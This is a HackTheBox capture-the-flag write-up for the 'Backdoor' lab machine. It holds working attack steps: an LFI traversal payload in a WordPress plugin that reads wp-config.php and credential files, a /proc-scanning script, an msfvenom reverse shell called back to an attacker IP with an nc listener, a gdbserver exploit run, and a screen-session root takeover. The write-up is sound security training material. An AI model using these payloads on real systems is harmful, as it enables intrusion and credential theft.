---
title: "Backdoor HackTheBox Writeup: WordPress LFI and gdbserver RCE"
description: >-
  Backdoor HackTheBox Easy Linux machine writeup covering WordPress Local File
  Inclusion Vulnerability (LFI), LFI to RCE (Abusing /proc/PID/cmdline),
  Gdbserver RCE Vulnerability, Abusing Screen (Privile
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - backdoor
  - wordpress-local-file-inclusion-vulnerability-lfi
  - lfi-to-rce-abusing-proc-pid-cmdline
  - gdbserver-rce-vulnerability
  - penetration-testing
  - privilege-escalation
---

# Backdoor

{% hint style="warning" %}
**Skills:**

* WordPress Local File Inclusion Vulnerability (LFI)
* LFI to RCE (Abusing /proc/PID/cmdline)
* Gdbserver RCE Vulnerability
* Abusing Screen (Privilege Escalation) (Session synchronization)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (933).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (934).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.11.125 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{E3B0575C-DF24-40E5-8B6C-8A6FB785B7A3}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (22,80,1337)

<figure><img src="../../../.gitbook/assets/image (935).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80,1337 10.10.11.125 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (936).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, insert the domain name associated with its IP address into the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/image (937).png" alt=""><figcaption></figcaption></figure>

### Port 80 - WordPress

**WordPress identification:**

With the **WhatWeb** tool, the service on port 80 is identified as WordPress.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (938).png" alt=""><figcaption></figcaption></figure></div>

**User enumeration:**

A valid user (admin) is discovered via a brute force attack:

<figure><img src="../../../.gitbook/assets/image (939).png" alt=""><figcaption></figcaption></figure>

```bash
wpscan --url http://backdoor.htb/ -e u  
```

<figure><img src="../../../.gitbook/assets/{B3BD7C39-E8C6-4781-A915-B897446509C8}.png" alt=""><figcaption></figcaption></figure>

**Enumeration of directories with Gobuster:**

Directory search:

```bash
gobuster dir -u http://backdoor.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (940).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Ebook-Download - LFI

Search **wp-content/plugins** to discover active plugins:

```
/wp-content/plugins
```

<figure><img src="../../../.gitbook/assets/image (951).png" alt=""><figcaption></figcaption></figure>

The **ebook-download** plugin presents an LFI vulnerability exploited via:

```
/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=../../../wp-config.php
```

<figure><img src="../../../.gitbook/assets/image (941).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (942).png" alt=""><figcaption></figcaption></figure>

This query allows you to download arbitrary files. By recovering the `wp-config.php` file

<figure><img src="../../../.gitbook/assets/image (943).png" alt=""><figcaption></figcaption></figure>

We get the following information:

* `wordpressuser`
* `MQYBJSaD#DxG6qbm`

<figure><img src="../../../.gitbook/assets/image (944).png" alt=""><figcaption></figcaption></figure>

This information does not allow you to connect to the `wp-admin` interface,

<figure><img src="../../../.gitbook/assets/{714DDFEC-5841-4262-9B98-D4B640500219}.png" alt=""><figcaption></figcaption></figure>

## Exploitation LFI

**Listing of sensitive files:**

List system users via /etc/passwd:

```bash
http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=/etc/
```

<figure><img src="../../../.gitbook/assets/image (945).png" alt=""><figcaption></figcaption></figure>

Attempts to recover the private SSH key of user `user`:

```bash
curl -s -X GET "http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=/home/user/.ssh/id_rsa"
curl -s -X GET "http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=/home/user/.ssh/id_rsa.pub"
```

These attempts probably fail due to restricted permissions on these files.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (946).png" alt=""><figcaption></figcaption></figure></div>

### **LFI - Proc**

**Process exploration**

Creating a Python script to extract process information by exploring `/proc/[PID]/cmdline`:

```python
#!/usr/bin/python3


from pwn import *
import requests, signal, time, pdb

def def_handler(sig, frame):

    print("/n/n[+]] Exiting.../n")
    sys.exit(1)

# Ctrl + c 

signal.signal(signal.SIGINT, def_handler)

# Global Variables 
main_url = "http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl="


def makeRequest():
    # /proc/PID/cmdline
    p1 = log.progress("Brute Force Attack")
    p1.status("Starting Brute Force Attack")
    sleep(2)

    for i in range(1, 1000):
        p1.status("Trying with PATH /proc/%s/cmdline" % str(i))
        url = main_url + "/proc/" + str(i) + "/cmdline"
        r = requests.get(url)

        if len(r.content) > 82:
            print("-------------------------------------------------------------------------------------")
            log.info("PATH: /proc/%s/cmdline" % str(i))
            log.info("Total length: %s" %len(r.content))
            print(r.content)
            print("-------------------------------------------------------------------------------------")

if __name__ == '__main__':
    makeRequest()
```

By analyzing the processes, port 1337 is identified as a **gdbserver** server.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (947).png" alt=""><figcaption></figcaption></figure></div>

## Port 1337 - gdbserver

An exploit for gdbserver is available on **Searchsploit**:

<figure><img src="../../../.gitbook/assets/image (948).png" alt=""><figcaption></figcaption></figure>

**gdbserver exploitation:**

```bash
searchsploit -m linux/remote/50539.py
```

1. Generate a reverse shell:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 PrependFork=true -o rev.bin
```

2. Start a listener on port 443:

```bash
nc -nvlp 443
```

3. Run the exploit:

```bash
python3 exploit.py 10.10.11.125:1337 rev.bin
```

<figure><img src="../../../.gitbook/assets/image (949).png" alt=""><figcaption></figcaption></figure>

Process the interactive shell for more stability:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag User.txt :)

<figure><img src="../../../.gitbook/assets/image (950).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### SUID - Screen:

#### SUID Binary Identification

We will search for files that have the SUID bit enabled on the system using the following command:

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (930).png" alt=""><figcaption></figcaption></figure>

#### Screen process analysis

To examine running Screen related processes, we use the following command:

```bash
ps -aux | grep "screen"
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (931).png" alt=""><figcaption></figcaption></figure></div>

We find the following process running:

{% code overflow="wrap" %}
```bash
/bin/sh -c while true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root /;; done
```
{% endcode %}

The above process shows that Screen is configured to create a root session if the `/var/run/screen/S-root/` folder is empty. With this setup we can exploit Screen to gain root access.

```bash
screen -x root/
```

### Flag root.txt :)

After accessing the Screen session as root, you now have administrator privileges.

<figure><img src="../../../.gitbook/assets/image (932).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{D1C032C5-4AF8-40F0-97F5-699BA4F70ECE}.png" alt="" width="527"><figcaption></figcaption></figure>
